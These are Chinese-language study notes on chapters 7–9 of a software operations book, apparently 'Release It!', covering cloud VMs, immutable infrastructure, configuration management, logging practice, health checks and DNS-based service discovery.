>    - 多数传统应用的配置把主机名或 IP 地址写在配置文件里；**但在 AWS，VM 的 IP 地址每次启动都变。**
>    - 如果应用必须把这些地址写进文件，就要向 Amazon 租用 **Elastic IP** —— **这招很好用，直到你需要很多个为止：一个基础 AWS 账户能获取的地址数量是有上限的。**

> [!tip] 云上 VM 的正确工作方式：**主动「志愿」接活，而不是被调度器派活**
> **一般规则是：VM 必须“志愿（volunteer）”来做工作，而不是由某个控制器把工作派（dole）给他们。** 这意味着**一台新 VM 应当能启动并加入任何处理负载的工作者池**：
> - **对 HTTP 请求：用 autoscaling + 负载均衡器（elastic load balancers 或 application load balancers）；**
> - **对异步负载：在队列上使用 competing consumers（竞争消费者）。**

> [!note] 云 VM 的网卡（呼应 Ch4 Sockets）
> - 默认很简单：**一个 NIC、一个私有 IP 地址。**
> - 但这未必是你想要的：
>   - **单个 NIC 能承载的流量有上限，这个上限基于可用 socket 数量。socket 号只在 1–65535 之间，所以单个 NIC 最多大约支撑 64,000 个连接。** → **你可能需要为了承载更多并发连接而增设生产 NIC。**
>   - **另一个增设 NIC 的好理由是承载监控与管理流量。** ⭐ **特别是：让每台服务器的前端 NIC 都开放 SSH 端口是个糟糕主意。更好的做法是设立一个单一入口（“bastion”或“jumphost”服务器），对 SSH 连接做强日志记录，然后通过私有网络从那里到达其他 VM。**

##### 7.2.7 Containers in the Cloud（p153）

> [!note] 双重挑战
> **跑在云 VM 上的容器同时结合了容器与云两方面的挑战：容器身份短暂、易逝；连接它们意味着跨不同 VM —— 甚至可能跨不同 zone 或 region —— 去连接端口。**
> - **把单个服务设计成跑在这类部署里，与设计成跑在数据中心的容器里差别不大。**
> - **大部分大挑战来自于把这些容器搭建成一个完整系统。在某种意义上，使用容器把一部分复杂性从一个个盒子（boxes）里推了出去，推进了控制平面。**（见 Ch10 Control Plane, p193）

---

#### 7.3 Wrapping Up（p153）

> [!note] 无论哪种环境都必须回答的三个问题
> 1. **网络是如何构成的？只有一张还是有好几张？一台机器是否会在不同网络上拥有承担不同职责的 NIC？**
> 2. **机器是否拥有持久的身份？**
> 3. **机器是否会被自动创建与销毁？如果是，我们如何管理它们的镜像？**
>
> > **“Finding or building the answer to these questions never appears on a Kanban board or a Jira ticket, but they’re essential to making a smooth transition to operations.”**
> > （**找到或构建这些问题的答案，从来不会出现在看板或 Jira 工单上 —— 但它们对平滑过渡到运维至关重要。**）
>
> **有了稳定的基础，接下来就要看这个环境里的单个机器实例该如何表现、我们该如何控制它们。下一章解答这些问题。**

---

### 第 8 章 Processes on Machines（p155）

> [!abstract] 本章定位
> 上一章看的是**环境**（网络、物理机、VM、容器、云），本章把镜头拉近到**单个实例**（instance）。实例要当"好公民"，必须做到四件事：**提供透明性（transparency）、接受控制、优雅地处理配置、管理连接**。
>
> 汽车业有句话：发动机需要**燃料、火、空气**才能工作。作者的版本是：**code、config、connection** —— 每台机器都需要正确的代码、正确的配置、正确的网络连接。
>
> 本章与第 5 章 **稳定性模式** 天然重叠：因为**"承受压力和侮辱时保持宽容与优雅"正是每个实例的职责**。

> [!warning] 术语混乱：先统一词汇
> 我们最大的障碍之一是**词汇跟不上技术**。有人说 "server" 指的是数据中心里物理机上的虚拟机；有人指的是操作系统里的一个**进程**而不是整机镜像；容器让这条线更模糊——容器里的进程同时也是宿主 OS 上的进程。那到底哪个该叫 "server"？
> **含糊的沟通在与运维打交道时尤其危险**：你说"重启一下 server"，你可能不知道对方要 bounce 哪台机器，也无法确定他是杀一个进程还是重启整台机器。

**术语约定（务必记住，后面全书都在用）：**

| 术语 | 定义 | 备注 |
|---|---|---|
| **Service** | 跨机器协作、共同交付一个功能单元的**进程集合** | 可能包含来自多个可执行文件的进程（应用代码 + 数据库）；可能对外只呈现**一个 IP**（后面有负载均衡），也可能用同一个 DNS 名暴露多个 IP |
| **Instance** | 同一个可执行文件的、位于**单台机器**（容器/虚拟/物理）上的一份安装，从属于一个负载均衡阵列 | 一个 service 可由多种可执行文件构成，但说到 instances，指的是**同一可执行文件跑在多个位置** |
| **Executable** | 构建过程产出的、机器可作为进程启动的**制品** | 编译型 = 二进制；解释型 = 源码。也涵盖需要预先安装的共享库 |
| **Process** | 机器上的操作系统进程；executable 的**运行时映像** | |
| **Installation** | 机器上存在的 executable 及其附属目录、配置文件和其他资源 | |
| **Deployment** | 在机器上**创建一个 installation** 的行为 | 必须自动化，部署定义（deployment definition）保存在源码控制里 |

> [!info] 建议复习原书图表：第 156 页 - 部署视图（Loan Request service）
> **Source Repository → (build) → Package Repository → (deploy) → Production（Machines 上的 Installation + Configs）**，中间由 **Deploy Pipeline** 把关。核心结论：**部署阶段所有文件都是"惰性"的（inert）**——这一层只关心把源码变成二进制、把二进制变成部署，本质是**搬文件**。

> [!info] 建议复习原书图表：第 157 页 - 运行时视图
> 4 台 Machine 各跑一个 Instance，前面两台 Machine 上跑 **haproxy**，对外地址 `10.10.128.19` / `10.10.128.20`，DNS 名 `loanrequest.example.com`。核心结论：**部署视图（静态）与运行时视图（动态）必须分开画**——大量架构混乱正源于试图把静态和动态两种视图塞进同一张图。

#### 8.1 Code（p157）

**Building the Code —— 建立"监管链"（chain of custody）**

开发者天然非常关注自己的代码，所以我们有很棒的工具来构建、存放、部署代码。但仍有一些**必须遵守的规则**，核心是：**你必须确切知道实例上跑的是什么代码**，并且必须建立一条从开发者一直延伸到生产实例的**强监管链**，让未经授权的一方**不可能**把代码偷偷塞进你的系统。

> [!tip] 监管链的五个具体要求
> 1. **从桌面开始**：开发者的代码必须在版本控制里。今天没有任何借口不用版本控制。
> 2. **只有代码进版本控制**：版本控制**不擅长**处理第三方库和依赖。
> 3. **依赖要从私有仓库下载**：依赖默认从 Internet 下载很方便但**不安全**——中间人攻击或上游仓库被攻破，都可能让某个依赖被**静默替换**。即使一开始从公网下载，也要尽快迁移到**私有仓库**；只有**数字签名与上游发布信息匹配**的库才能入库。
> 4. **别忘了构建系统的插件**：作者一位不愿具名的同事描述过一次针对其公司产品、意在攻击其企业客户的入侵——**攻击是通过一个被攻陷的 Jenkins 插件引入的**。
> 5. **开发者机器上不做生产构建**：开发机是被彻底污染的（装了各种垃圾、玩游戏、逛可疑网站、浏览器塞满流氓工具栏和伪造的"搜索增强"）。**只在 CI 服务器上做生产构建**，并让 CI 把二进制放进一个**其他人无法写入**的安全仓库。

> [!warning] Maven 笑话背后的真问题
> "Maven 会把半个 Internet 下载下来才能跑一次构建"——这句玩笑的另一面是：**你的构建供应链有半个 Internet 那么大**。依赖的**签名校验**与**私有仓库**不是可选项。

**Immutable and Disposable Infrastructure（p158）**

Chef、Puppet、Ansible 这类**配置管理工具**的核心是**对运行中的机器施加变更**：用脚本 / playbook / recipe（各家术语不同）把机器从状态 A 迁到状态 B。每次变更后，机器应该能被最新的脚本完整描述。

> [!info] 建议复习原书图表：第 159 页 - "层层抹灰"（layers of stucco）式配置管理
> **Base Image → Config Mgmt（反复施加 Config Scripts + Package Repository）→ State 1 → State 2 → State 3**。核心结论：机器最终状态是**变更历史的函数**，而不是任何一份脚本的函数。

> [!warning] "层层抹灰"式配置管理的两大硬伤
> **1. 副作用悄悄潜入，且不被 recipe 描述。**
> 例：某个 Chef recipe 用 RPM 装第三方包的 **12.04** 版，该包的 post-install 脚本改动了一些 TCP 调优参数。一个月后 Chef 装了更新的 RPM，但新 RPM 的 post-install **只改了原参数的一个子集**。于是机器进入了一个**既不能被旧 recipe 也不能被新 recipe 重建出来**的状态——它是**变更历史的产物**。
>
> **2. 机器或脚本"只完成了一半"。**
> 这会把机器留在**未定义状态**。配置管理工具花了很大力气把未知机器状态**收敛**到已知状态，但并不总是成功。

**DevOps 与云社区的相反主张**：更可靠的做法是**永远从已知的基础镜像出发，施加一组固定的变更，然后永不试图给这台机器打补丁或更新**。需要变更时，**从 base 重新开始创建一个新镜像**。

> [!info] 建议复习原书图表：第 160 页 - 不可变基础设施
> **每份 Base Image 各自独立地施加一次变更，直接产出 State 1 / State 2 / State 3**——三条路径彼此不叠加。核心结论：**状态不再由历史决定，而由"基础镜像 + 一次固定变更"决定**，因此可被确定性地重建。

> [!note] "不可变基础设施"与"可丢弃性"
> 容器是最好的例子：容器的"文件系统"就是仓库里的一份**二进制镜像**，它承载实例上跑的代码。要部署新代码时**不打补丁，而是构建一个新容器**，启动它，然后把旧的扔掉。
> 这种**可丢弃性（disposability）把重点放对了地方**：重要的是我们可以把环境**一块一块地、或整体地扔掉重来**。

#### 8.2 Configuration（p160）

> [!abstract] 为什么配置是稳定性问题
> 每一款生产级软件都有**成堆（scads）的可配置属性**：主机名、端口号、文件系统位置、ID 号、魔法密钥、用户名、密码、彩票号码……**任何一个配错，系统就坏了**。即使系统大部分时间看起来正常，它也可能在**凌晨 1 点夏令时切换的那一刻**崩掉。
>
> **"配置"同时具备"隐藏的耦合"和"高复杂度"这两个导致操作失误的最大因素。** 这让系统处于风险之中，因为**配置是系统用户界面的一部分**——而且是它最被忽视的那群用户所使用的界面：**支持和运维它的开发者与运维人员**。

**Configuration Files（p160）**

配置"入门套件"就是实例在启动时读取的一个或一组文件。要点：

| 准则 | 说明 |
|---|---|
| **区分"管道配置"与"环境配置"** | 配置文件可能深埋在代码库目录结构里、甚至分布在多个目录。有些代表基础应用管道（如 API routes），有些**必须按环境变化**。 |
| **每台机器不同的属性单独放** | 同一套软件跑在多个实例上，某些属性**按机器变化**。把这些属性放在**单独的地方**，这样永远没人需要问"这两个值本来就应该不一样吗？" |
| **二进制不随环境变，属性随环境变** | 我们不希望实例二进制每环境一份，但**希望属性每环境一份**。这意味着**代码应该到部署目录之外去寻找每环境配置**。 |
| **配置是整个企业里最敏感的信息** | **生产数据库密码**就在这些文件里。必须防篡改、防窥视。 |

> [!warning] 一个真实的量级：GitHub 上标题为 "Removed password" 的提交
> 作者写书时，GitHub 上有 **288,093** 个标题为 **"Removed password"** 的提交。"明天这个数字会更高。"
>
> 这不是说配置**完全不能**进版本控制，而是：**要把配置放在与源码不同的仓库里**，把访问权限限定给该有的人，并确保你有**授予和撤销访问权限的控制手段（流程、程序、以及有人真的去跟进）**。

**Configuration with Disposable Infrastructure（p161）**

在 EC2 或容器平台这类**基于镜像**的环境里，配置文件**无法按实例变化**。坦白说，有些实例存在的时间短到**套用静态配置毫无意义**。于是需要别的方式告诉新实例"你此生的使命是什么"——两条路：**启动时注入配置**，或**使用配置服务**。

> [!tip] 方案 A：注入式配置（Injected Config）
> - 形式：**环境变量**或**一段文本 blob**。
> - EC2 允许把 **"user data"** 作为文本 blob 传给新虚拟机。要用它，镜像里必须**预先有代码知道怎么读取和解析**它（可能是 properties 格式，也可能是 JSON 或 YAML）。
> - **Heroku 偏好环境变量。**
> - 代价：**应用代码必须对自己的目标部署环境有一定认知。**
> - **作者建议：大多数小团队用注入式配置更好。**

> [!warning] 方案 B：配置服务（ZooKeeper / etcd）—— 高危依赖
> 实例代码主动去一个**众所周知的位置**拉取自己的配置。ZooKeeper 和 etcd 都是流行的选择。
>
> **但这会建立一条对该配置服务的硬依赖：它的任何停机立刻就是"Severity 1"级事故**——配置服务不可用时实例**无法启动**，而按定义我们又正处在一个实例频繁启停的环境里。
>
> **务必非常小心：**
> - ZooKeeper 和 etcd（以及任何其他配置服务）都是**复杂的分布式系统软件**；
> - 必须有**精心规划的网络拓扑**以最大化可用性；
> - 必须**非常小心地做容量管理**；
> - **ZooKeeper 是 scalable 但不是 elastic**——增删节点是有破坏性的；
> - 换言之，这些服务**要求很高的运维成熟度**，并且带有**可观的额外开销**。
>
> **不值得为了支撑一个应用就引入它们。只把它们作为组织层面更大战略的一部分来使用。**

**Naming Configuration Properties（p161 边栏）**

属性名要足够清晰，帮助用户避免"**非受迫性失误**"（unforced errors）。

> [!question] 看到一个叫 `hostname` 的属性，你怎么知道该填哪个 hostname？
> 是"我的主机名"、"被授权调用方的名字"、还是"我在秋分时调用的那台主机"？
>
> **按其功能（function）命名，而不是按其性质（nature）命名。**
> 别因为它是一个 hostname 就叫它 `hostname`——那就像因为一个变量是整数就叫它 `integer`、是字符串就叫它 `string` 一样。**可能是真的，但毫无帮助。**
> 叫它 **`authenticationProvider`**，管理员立刻就知道要去找一台 LDAP 或 Active Directory 主机。

#### 8.3 Transparency（p162）

> [!abstract] 开篇类比：轮机工程师的"环境感知"
> **船上的轮机工程师能靠巨形柴油机的声音判断出什么时候要出事。** 他们通过与发动机朝夕相处，学会了分辨**正常、标称、异常**。他们被环境的声音与节奏所包围，一旦有异常，他们对发动机内部联动关系的知识能让他们**凭一两条线索**就快速而准确地定位问题——快到看起来像通灵。
>
> 船舶动力装置通过**环境声音与振动、带量化信息的仪表**，以及极端（通常是坏的）情况下的**气味**来辐射信息。**我们的系统天然没有这种暴露度**：它们跑在看不见、没有面孔、远在天边的盒子里。我们看不见也听不见风扇转动，没有巨大的卷盘磁带机来回穿梭。
>
> **要想获得轮机工程师那种天然习得的"环境感知"，我们必须主动把透明性构建进系统。**

**定义**：透明性指的是让**运维、开发者、业务出资方**能够理解系统的**历史趋势、当前状况、瞬时状态、以及未来预测**的种种性质。

> [!tip] 三句必须记住的话
> 1. **透明的系统会交流；在交流的过程中，它们训练了照看它们的人类。**
> 2. **调试一个透明的系统要容易得多，因此透明系统比不透明系统成熟得更快。**
> 3. **没有透明性的系统无法在生产环境长期存活。**

> [!note] 为什么没有透明性就一定会衰败（逻辑链）
> - 管理员不知道系统在做什么 → 就无法**调优和优化**；
> - 开发者不知道生产环境里什么行得通、什么行不通 → 就无法**逐步提升可靠性与韧性**；
> - 业务出资方不知道**是否在靠它赚钱** → 就不会为后续工作**掏钱**。
>
> 缺少透明性，系统会**漂移到衰败之中，每个版本都稍微更差一点**。系统要能良好地成熟，**当且仅当**它具备某种程度的透明性。
>
> 另外一句很尖锐的：做技术或架构变更时，你**完全依赖**从现有基础设施采集到的数据。**好的数据带来好的决策。在缺乏可信数据的情况下，决策会由别人的政治影响力、偏见、或者谁的"高管发型"最帅来替你做出。**

> [!note] 本章与第 10 章的分工
> 本章是**第一刀**：单个机器/服务实例必须做什么来创建透明性。第 10 章 **控制平面** 会讲如何**把实例级信息与其他来源编织在一起**，创造出**系统级**透明性（历史分析、当前状态、瞬时行为、未来预测）。
> **单个实例的职责就是：暴露出足够的数据，使这些视角成为可能。**

**8.3.1 Designing for Transparency（p163）**

透明性来自**刻意的设计与架构**。"后期添加透明性"的效果，大概等同于"后期添加质量"——也许能做，但比一开始就内建要付出**大得多的努力和成本**。

> [!warning] 两个"局部可见性"陷阱
> **1. 局部可见性导致局部优化。**
> 案例：某零售商做了一个大项目，想让商品**更快出现在站点上**。每晚的更新作业要跑到凌晨 5、6 点，而它需要**接近午夜**就完成。项目优化了给站点输送内容的那串批处理作业，**达成目标——批处理提前两小时完成**。
> **但商品依然是凌晨 5、6 点才出现在站点上**，因为还有一个**长时间运行的并行进程**没完成。**对批处理作业的局部优化，没有任何全局效果。**
>
> **2. 一次只看一个应用，会掩盖规模化效应（scaling effects）。**
> 案例：观察**单台**应用服务器上的 cache flush，不会暴露出"**每台服务器都在把条目从其他所有服务器的缓存里挤出去**"这一事实——每次展示一个商品，都会意外地触发一次更新，从而向**所有其他服务器**发出缓存失效通知。
> **当所有缓存的统计数字出现在同一个页面上时，问题一目了然。** 没有这种可见性，我们会**加很多台服务器**来凑容量——**而每加一台都会让问题更严重**。（参见 **Dogpile** 与 4.7 Scaling Effects）

> [!tip] 设计透明性时的耦合原则：外骨骼，不是神经系统
> 监控框架很容易侵入系统内部。**监控与报表系统应该像长在系统外面的"外骨骼"（exoskeleton），而不是被编织进系统内部。**
>
> 尤其要**留在实例之外**的三类**策略决策**：
> 1. **哪些指标应该触发告警**；
> 2. **阈值设在哪里**；
> 3. **如何把状态变量"汇总"（roll up）成一个整体系统健康状态**。
>
> 理由：这些是**策略**，它们的变更节奏与应用代码**完全不同**。

**8.3.2 Enabling Technologies（p164）**

运行在实例上的进程**天生完全不透明**：除非你挂个调试器，否则它几乎不暴露任何关于自身的信息。它可能在正常工作，可能只剩最后一个线程在跑，也可能在原地打转什么都没干。**就像薛定谔的猫，在你去看它之前，无法判断这个进程是死是活。**

所以**第一个技巧就是把信息弄出进程**。这些使能技术分两类：

| 类别 | 定义 | 何时集成 | 优点 | 代价 |
|---|---|---|---|---|
| **黑盒（black-box）** | 位于**进程之外**，通过外部可观测的东西审视进程 | 系统交付**之后**再实现也可以，通常由运维来做 | 被观测的系统**完全不知情** | 能拿到的信息受限于外部可见面 |
| **白盒（white-box）** | **跑在进程内部**，通常表现为语言特定的库（agent） | **必须在开发期集成** | 提供 API，应用可**直接调用**，因此能发出**非常具体、切题**的事件与指标，透明性大幅提升 | 与语言和框架**耦合更紧** |

> [!note] 白盒耦合"值得"
> 白盒技术带来的耦合，与它提供的**清晰程度**相比，**是一个很小的代价**。
> 同时，即使是黑盒技术，开发期也可以做些事情来方便它们——**良好的日志就是一例**：实例应把健康信息和事件写到**纯文本文件**里，任何 log scraper 都能采集，且**不干扰服务器进程**。

**8.3.3 Logging（p165）**

> [!tip] 一个值得偶尔自嘲的事实
> 尽管在"企业应用管理"套件和那些带巨大等离子屏、显示彩色网络拓扑图的炫酷运维中心上砸了数百万研发经费……**朴素的日志文件仍然是最可靠、最通用的信息载体。** 身处 21 世纪，日志文件依然是我们最有价值的工具之一。
>
> 日志**属于白盒技术**（必须广泛地织进源码），但它无处不在有几个好理由：日志反映应用内部的活动 → 揭示**瞬时行为**；日志**是持久化的** → 可回溯理解系统状态（尽管常常需要一些"消化"才能把状态变迁追溯成当前状态）。
>
> **耦合最松的监控手段就是日志文件**——现存的所有框架和工具都能抓日志。想避免与某个特定监控工具/框架紧耦合，就用日志。这种松耦合也让它**在开发期同样有价值**（那时你多半还没有运维工具）。

**8.3.4 Log Locations（p165）**

> [!warning] 应用安装目录下的 logs 目录是错误做法
> 尽管所有应用模板都这么生成。**日志文件可能很大、增长很快、消耗大量 I/O。**
> - **物理机**：把日志放在**单独的磁盘**上，让机器能并行使用更多 I/O 带宽，并减少对繁忙磁盘的争用。
> - **即使跑在 VM 里**：也该把日志与应用代码分开。**代码目录需要被锁定，写权限越少越好（理想是零）。**
> - **容器**：通常**直接往 stdout 打**，由容器自身捕获或重定向。
>
> **把日志位置做成可配置的**，管理员只要设对属性即可；**不做成可配置，他们照样会自己挪**——而且多半是用一堆 **symlink**，你不会喜欢那种做法（UNIX 下每次 open 有少量 I/O 惩罚，但与争用繁忙磁盘相比不算什么；也有人把专门的日志文件系统直接挂载在安装目录下面）。

**8.3.5 Logging Levels（p166）**

人类阅读（哪怕只是扫）一个陌生系统的日志时，会从中学习"**正常**"对该系统意味着什么。有些应用（尤其年轻的）很吵，日志里一大堆错误；有些很安静，正常运行时什么都不报。**无论哪种，应用都会训练照看它们的人类，让他们知道什么是健康的、正常的。**

> [!warning] 最常见的日志错误：把开发者当成了日志的主要消费者
> **事实上，管理员和运维工程师花在这些日志上的时间，远远超过开发者。**
> **日志应该面向生产运维，而不是面向开发或测试。**
>
> 直接后果：**任何以 "ERROR" 或 "SEVERE" 级别记录的东西，都应该是需要运维采取行动的事情。**
> - 不是每个异常都要记成 error。**仅仅因为用户输入了错误的信用卡号、校验组件抛了异常，并不意味着需要有人为此做点什么。** → 业务逻辑或用户输入的错误记成 **warning**（或者干脆不记）。
> - **把 "ERROR" 留给真正的严重系统问题。**

> [!tip] 作者给的三条判定示例（可直接当规则用）
> - **断路器 跳闸到 "open"** → **是 error**。正常情况下不该发生，而且很可能意味着**连接另一端**需要采取行动。
> - **连不上数据库** → **是 error**。网络或数据库服务器出了问题。
> - **`NullPointerException`** → **不自动就是 error**。

**8.3.6 Debug Logs in Production（p167 边栏）**

> [!warning] 作者的"个人怨念"：生产环境开 debug 日志
> 这**很少是个好主意**，而且会制造**如此之多的噪音**，以至于真正的问题被埋在成吨的方法调用轨迹和无聊的检查点里。
> **要把 debug 留在生产环境，只需要一次配错级别的提交就够了。**
>
> **建议：在构建流程里加一个步骤，自动移除任何启用 debug 或 trace 日志级别的配置。**

**8.3.7 Human Factors（p167）**

> [!note] 日志文件是一种"人机界面"
> 首要的一点：**日志是人类可读的**。这意味着它们构成了一种**人机界面（human-computer interface）**，因此**必须从人因工程（human factors）的角度来审视**。
>
> 这听起来可能很琐碎甚至可笑，但**在高压情境下（比如一次 Severity 1 事故），人类对状态信息的误读会延长或加剧问题**。
> **三哩岛核反应堆的操作员误读了冷却剂压力和温度数值的含义，导致他们在每一个转折点上采取了恰好错误的行动。**（见 *Inviting Disaster* [Chi01], pp. 49–63）
>
> 我们的系统坏掉时多半不会排放放射性蒸汽，但**会排放我们的钱和我们的声誉**。因此我们有责任确保日志向阅读它们的人类传递**清晰、准确、可据以行动**的信息。
>
> **格式要尽可能易读**：那些会**折断列**、造成**参差不齐的左右扫视路径**的格式，不是人类可读的格式。

**8.3.8 Voodoo Operations（p167）**

> [!abstract] 人类天生倾向于"发现模式"——哪怕模式并不存在
> 在 *Why People Believe Weird Things* [She97] 里，Michael Shermer 讨论了模式检测的进化影响：早期人类中，**未能检测到一个真实模式**（比如一片光影其实是一只豹子）的人，**比那些检测到了并不存在的模式、并从一丛恰好看起来像豹子的灌木旁跑开的人，更不可能把基因传下去**。
>
> 换言之：**假阳性（"检测"到一个并不存在的模式）的代价极小，而假阴性（漏掉一个真实存在的模式）的代价极高。** Shermer 认为这种进化压力造就了**迷信倾向**。

> [!warning] 真实案例：持续六个月的"巫术运维"
> 系统濒临故障时，运维管理员必须以极快的速度走完 **观察 → 分析 → 假设 → 行动**。如果那个行动**看起来**解决了问题，它就进入了传说（lore），甚至可能进入正式的知识库。**但谁说那就是正确的行动呢？如果只是巧合呢？**
>
> 作者早期一个电商应用里就发现了这么一个**不比巫术好多少**的做法：他碰巧在某位管理员的格子间里，她的寻呼机响了。看到消息后，她**立刻登录生产服务器，开始做数据库 failover**。
> 作者又好奇又有点惊恐地问怎么回事。她说：**这条消息表明某台数据库服务器即将失败，所以必须 failover 到另一个节点并重启主库。**
>
> 作者看了那条消息，**打了个寒颤**——消息写的是：
> ```
> "Data channel lifetime limit reached. Reset required."
> ```
> 他当然认得这条消息，**因为是他自己写的**。问题是：**它跟数据库毫无关系。** 那是一条 **debug 消息**，意思是：通往外部供应商的一条加密通道已经运行了足够久，由于该通道已服务的数据量，加密密钥**很快会变得容易被破解**。这件事**大约每周发生一次**。
>
> **问题的一部分在于措辞**："Reset required" **没有说清是谁来做这个 reset**。看代码的话很清楚——**应用自己在发出这条消息之后立刻就重置了通道**——但**消息的消费者并没有代码**。而且这是一条他**为了了解正常流量下的发生频率而留着的 debug 消息，后来忘了关掉**。
>
> **这个神话的起源**：可追溯到大约六个月前上线后不久的一次系统故障——那条 "Reset required" 是数据库宕机前**最后记录**的东西。**两者没有因果关系，只有时间关系**（那次数据库崩溃毫无预兆，需要供应商的补丁，我们在事故后不久才打上）。
> **这条时间上的关联，加上一条含糊、晦涩的消息，导致运维团队在业务高峰时段做了长达六个月的每周数据库 failover。**

**8.3.9 Final Notes on Logging（p168）**

> [!tip] 两条收尾准则
> 1. **消息里要包含一个可用于追踪事务步骤的标识符**：用户 ID、会话 ID、事务 ID，甚至请求进来时分配的一个任意数字。**当你要去读一万行日志时（比如事故之后），有一个可以 grep 的字符串能省下海量时间。**
> 2. **有趣的状态变迁要记录日志**，即使你打算用 SNMP trap 或 JMX notification 来通知监控系统。**记录状态变迁只多花几秒钟编码，却为下游留出了选择余地**；而且**状态变迁的记录在事后复盘（postmortem）调查中极为重要**。

**8.3.10 Instance Metrics（p169）**

实例本身说不出太多关于**整体系统健康**的话，但它应该**发出可被集中采集、分析和可视化的指标**。

- 最简形式：**周期性地往日志里吐一行统计数字**。你的日志抓取工具越强，这个选项越有吸引力。**在大型组织里，这大概是最好的选择。**
- 越来越多的系统把指标采集**外包**给 New Relic、Datadog 这类公司：它们为不同应用和运行时环境提供插件（Python 应用一个、Ruby 应用一个、Oracle 一个、Microsoft SQL Server 一个……）。**小团队用这类服务能快很多**，不必花时间照料指标基础设施——**那部分开销可能相当可观**。
- 一句来自 Netflix 开发者的俏皮话：**"Netflix 是一个以流媒体为副业的监控系统。"**

**8.3.11 Health Checks（p169）**

指标**难以解读**——需要花时间学习"正常"在指标上长什么样。为了得到**更快、更简单的摘要信息**，我们可以在实例内部做一个 **健康检查（health check）**：它就是一个页面或 API 调用，揭示**应用对自身健康度的内部视图**，返回数据供其他系统读取（哪怕只是排版漂亮的 HTML）。

> [!tip] 健康检查至少应报告以下五项
> 1. **主机 IP 地址**（可能多个）
> 2. **运行时/解释器的版本号**（Ruby、Python、JVM、.NET、Go 等）
> 3. **应用版本或 commit ID**
> 4. **该实例是否正在接受工作（accepting work）**
> 5. **连接池、缓存、**断路器** 的状态**

> [!note] 健康检查在流量管理中的关键作用
> - 健康检查是**流量管理**的重要组成部分（第 9 章 **互联** 详述）。
> - **实例的客户端不应该直接看健康检查**，它们应该通过**负载均衡器**访问服务。
> - 负载均衡器可用健康检查判断机器是否崩溃，**也可以用它来做 "go live" 切换**：**当新实例的健康检查从 failing 变为 passing，就意味着应用完成了启动。**（呼应 **优雅停机** 的反向：优雅"上线"）

#### 8.4 Wrapping Up（p170）

> [!note] 小结与过渡
> 实例是构成系统的基本砖块，像《我的世界》里的圆石——单看没什么意思，但我们能用它们造出惊人的东西。**如果我们在"打造跑在实例里的代码"这件事上做得好，就能做出坚固的大尺度结构。这意味着实例必须是为生产而设计的。**
>
> 我们已经看到如何使它们**可部署、可配置、可监控**。现在需要看的是：**如何把实例连接成一个整体系统**。
> 这个 **"interconnect" 层提供了我们许多最重要的可用性与安全机制，却常常被忽视。**

> [!info] 原书的一处小不一致（按红线要求如实标注）
> 本章导言说实例需要做到"**transparency、accepting control、handling configuration、managing connections**"，并把口号概括为 **"code, config, and connection"**。但本章实际的小节只有 **Code（8.1）、Configuration（8.2）、Transparency（8.3）**——**并没有一个名为 "Connections" 的小节**。
> 关于连接的管理实际落在**第 9 章 Interconnect**（DNS、负载均衡、流量管理、服务发现）以及第 5 章的 **超时**/**断路器** 里。复习时别在这里找丢了的小节。

---

### 第 9 章 Interconnect（p171）

> [!abstract] 本章定位：从"实例"走向"系统"
> 上一章看的是跑在机器上的实例。但说真的，**谁会对一个孤零零跑着的实例感兴趣？一个独立进程跟待在荒岛上没两样。** 本章继续**向外拉镜头**，看实例之间如何协同工作、如何互相找到对方、以及调用方如何调用它们。
>
> **五层示意（再次出现，务必记住）：**
> | 层 | 内容 |
> |---|---|
> | **Foundation** | Hardware, VMs, IP addresses, physical network |
> | **Instances** | Services, processes, components, instance monitoring |
> | **Interconnect** | Routing, load balancing, failover, traffic management |
> | **Control Plane** | System monitoring, deployment, anomaly detection, features |
> | **Operations** | Security, availability, capacity, status, communication |
>
> **互联层（interconnect）涵盖了把所有实例编织成一个有凝聚力系统的全部机制**——流量管理、负载均衡、服务发现。**互联层是我们真正能创造高可用性的地方。** 与实例层一样，这里同样需要透明性与可控性。**而且这一切都不会自动发生。**

#### 9.1 Solutions at Different Scales（p172）

> [!tip] 选型三问：按"变化率 / 运维支撑 / 全局知识"来评估
> 随着我们往上走进互联层、**控制平面** 和运维层，必须考虑**什么方案适合你的组织**。作者给出的三个评估维度：
> 1. **它支持什么样的变化率 / 动态性（rate of change / dynamism）**
> 2. **它需要多少运维支撑（operational support）**
> 3. **它需要多少全局知识（global knowledge）**

| | **大型团队 / 部门**（数百个小服务） | **小企业**（几个开发者） |
|---|---|---|
| **推荐** | 使用 **Consul 或其他动态发现服务** | **直接用静态 DNS 条目** |
| **理由** | 运行和维护 Consul 的成本可以**轻松摊销**到受益的团队数量上；变化率高到足以证明"高度动态"的方案是合理的 | 变化不会那么快，开发者自己就能保持服务信息最新 |
| **变化率** | 高——服务集合与实例位置都高速变化，**静态配置无法跟上**（一天要重配好几次） | 低 |
| **运维面** | 服务发现本身也是一个 service，**增加了运维表面积**（"service area"双关）；但大公司有专门运维团队甚至 platform/ecosystem 团队来跑这些工具 | 可能根本没有独立运维团队，开发者可能还一起吃午饭 |

> [!warning] 三条必须"加点保留"地看待
> 1. **服务发现服务本身也是一个服务** → 它会失败、会被压垮。
> 2. **在大公司里，不可能每个开发者都知道其他所有开发者的改动** —— 指望服务消费方持续跟进提供方的 IP 变化是不现实的，尤其在高度虚拟化 / 云 / 容器基础设施里。
> 3. **这个平衡点一直在移动**。大公司不断拓展动态平台的边界，给我们带来 Spinnaker、Kubernetes、Mesos、Consul 这样的工具。**曾经监控软件要花上百万美元，现在开源统治了这个领域，再小的团队也必须要有监控。** 开源运维工具在**民主化**这些能力。

#### 9.2 DNS（p173）

对小团队来说，DNS **很可能是最好的选择**，尤其在变化缓慢的基础设施里（专用物理机、长期存在的专用虚拟机）——**IP 地址稳定到足以让 DNS 发挥作用**。

**9.2.1 Service Discovery with DNS（p173）**

> [!note] DNS 式的"服务发现"更像夏洛克·福尔摩斯，而不是 Siri
> "服务发现"通常意味着某种自动化的查询与响应，**但在 DNS 这里不是**。用 DNS 调用另一个服务时，发现过程是**人工的**：你的团队需要找到服务 Owner，**把 DNS 名从他们手里撬出来**（极端情况下可能需要交换人情，比如一箱六罐装啤酒）。走完这套"人类协议"之后，你只要把那个 host 名写进配置文件，然后就可以忘掉它了。
>
> **责任划分规则：**
> - 提供方**只有一个 DNS 名** → 意味着**提供方**负责负载均衡与高可用性；
> - 提供方**有多个名字** → 那就由**调用方**来在它们之间做均衡。

> [!tip] 用逻辑服务名，而不是物理主机名
> 用 DNS 时，重要的是**调用一个逻辑服务名**，而不是物理主机名。**即使这个逻辑名只是底层主机的一个别名，也仍然更好**：别名只需要在**一个地方**（名字服务器的数据库）修改，而不是在每个消费方应用里改。

